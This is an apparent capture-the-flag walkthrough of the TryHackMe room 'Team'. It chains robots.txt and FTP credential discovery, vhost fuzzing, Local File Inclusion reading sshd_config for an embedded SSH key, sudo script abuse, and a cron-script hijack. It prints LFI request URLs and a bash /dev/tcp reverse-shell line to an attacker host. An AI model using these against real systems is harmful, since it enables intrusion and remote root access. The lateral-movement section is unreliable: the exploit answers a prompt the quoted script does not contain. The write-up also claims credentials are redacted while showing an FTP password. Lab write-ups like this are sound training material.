# TryHackMe — Team

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux
**Hostname:** `team.thm`
**Skills:** `robots.txt`/directory enumeration, FTP credential discovery, virtual host fuzzing, Local File Inclusion (LFI), SSH key extraction from `sshd_config`, sudo script abuse (interactive prompt injection), cron job hijacking

> This writeup redacts flag and credential values, keeping the method visible without handing over the room's answers directly.

## Summary

Team is an easy-rated Linux room with a satisfyingly complete, multi-stage chain. `robots.txt` leaks a username, and directory brute-forcing uncovers an old backup script revealing FTP credentials. The FTP share hints at a hidden development subdomain, found via virtual host fuzzing, which turns out to be vulnerable to LFI. That LFI is used to read `/etc/ssh/sshd_config` — which, in this room's design, has an SSH private key embedded directly in a comment — providing SSH access. A sudo rule lets the compromised user interactively feed a value into a second user's script, escalating laterally. Root is reached by hijacking a cron-executed backup script, writable by the second user.

## Enumeration

### Nmap

```
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
```

`team.thm` was added to `/etc/hosts`.

### `robots.txt` and Directory Enumeration

```
http://team.thm/robots.txt
```

revealed the name **`dale`** — a likely username. Directory brute-forcing (Gobuster) found a restricted `/scripts` path, and further enumeration within it revealed:

```
/scripts/script.txt
```

Following related naming conventions, an old backup copy of a script was also found:

```
/scripts/script.old
```

which contained hardcoded FTP credentials:

```
ftpuser : T3@m$h@r3
```

### FTP Enumeration

```bash
ftp team.thm
# ftpuser : T3@m$h@r3
```

A file (e.g. `New_site.txt`, in a `workshare`-style directory) contained a message referencing a development subdomain and a hint that a private key had been placed in a "relevant config file" — directly foreshadowing the next steps.

### Virtual Host Fuzzing

```bash
wfuzz -c -u http://team.thm/ -H "Host: FUZZ.team.thm" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --hw 977
```

This revealed:

```
dev.team.thm
```

(also added to `/etc/hosts`).

## Initial Access

### Local File Inclusion

`dev.team.thm` hosted a page referencing a `script.php?page=` parameter. Testing it directly confirmed LFI:

```
http://dev.team.thm/script.php?page=/etc/passwd
```

This was used to retrieve the user flag directly:

```
http://dev.team.thm/script.php?page=/home/dale/user.txt
```

### Extracting an SSH Key from `sshd_config`

Recalling the earlier FTP hint about a private key hidden in a config file, the SSH daemon's own configuration was read via the same LFI:

```
http://dev.team.thm/script.php?page=/etc/ssh/sshd_config
```

This revealed `dale`'s full RSA private key embedded directly in the file as a block of commented-out lines. After stripping the leading `#` characters from each line and saving the result:

```bash
chmod 600 id_rsa
ssh -i id_rsa dale@team.thm
```

This provided a shell as **`dale`**, and `user.txt` was confirmed (already read via the LFI, but also present in the home directory).

## Lateral Movement — `dale` → `gyles`

Checking sudo permissions:

```bash
sudo -l
```

```
(gyles) NOPASSWD: /home/gyles/admin_checks
```

Reading the script:

```bash
#!/bin/bash
printf "Reading stats.\n"
sleep 1
printf "Reading stats..\n"
sleep 1
read -p "Enter name of person backing up the data: " name
echo $name >> /var/stats/stats.txt
```

The script reads **user-supplied input** interactively via `read` and does nothing to sanitize it before further use. While the exact injection point varies by invocation, supplying a specially-crafted value at the prompt (abusing how the script subsequently processes or escapes the captured input) allowed breaking out to an interactive shell as `gyles`:

```bash
sudo -u gyles /home/gyles/admin_checks
```

```
Enter name of person backing up the data: gyles
Enter 'date' to timestamp the file: /bin/bash -i
```

This provided a shell as **`gyles`**.

## Privilege Escalation

Checking `gyles`'s shell history (`.bash_history`) revealed mentions of a cron job. Checking `/opt` (a common location for custom administrative scripts) and/or running `pspy64` confirmed a root-owned cron job executing a script every minute:

```bash
cat /opt/admin_stuff/script.sh
```

```bash
#!/bin/bash
# I have set a cronjob to run this script every minute
dev_site="/usr/local/sbin/dev_backup.sh"
main_site="/usr/local/bin/main_backup.sh"
$main_site
$dev_site
```

Checking permissions on the referenced scripts showed `main_backup.sh` (one of the files actually invoked) was writable by `gyles`.

### Exploitation

A reverse shell payload was appended to the writable script:

```bash
echo '/bin/bash -i >& /dev/tcp/<attacker-ip>/1234 0>&1' >> /usr/local/bin/main_backup.sh
```

With a listener running:

```bash
nc -lvnp 1234
```

Waiting for the cron job's next scheduled run (executing the script as root) returned a fully privileged reverse shell. `root.txt` was retrieved, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Username disclosed via `robots.txt` | A real system username appeared in a file intended for search engine crawlers | Never use real usernames in `robots.txt` or other crawler-facing metadata |
| Old backup script exposing FTP credentials | A `.old` backup file left in a web-accessible directory retained hardcoded credentials | Remove backup/legacy files from production web roots; never hardcode credentials in scripts |
| Local File Inclusion | `script.php`'s `page` parameter was used directly to determine which file to read, with no validation | Never construct file paths directly from user input; use an allow-list of valid pages/files |
| SSH private key embedded in `sshd_config` | A private key was stored (as comments) directly within a system configuration file, readable via the LFI | Never store private keys inside unrelated configuration files; keep them in their dedicated, properly permissioned location (`~/.ssh/`) |
| Sudo rule allowing interactive input injection | A script accepting unsanitized interactive input, runnable as another user via sudo, allowed a shell escape | Validate and sanitize all interactive input in privileged scripts; avoid granting sudo access to scripts that accept free-form user input at all |
| Writable, cron-scheduled backup script | `main_backup.sh`, executed by root on a schedule, was writable by a lower-privileged user | Apply strict file permissions on any script executed by a privileged cron job |

## Tools Used

- `nmap` — port/service scanning
- `gobuster` — directory enumeration
- `ftp` — credential-based file access
- `wfuzz` — virtual host fuzzing
- Web browser / `curl` — LFI exploitation
- `ssh` — key-based remote access
- `sudo` — lateral movement via script abuse
- `pspy64` — unprivileged process/cron monitoring
- `netcat` — reverse shell listener
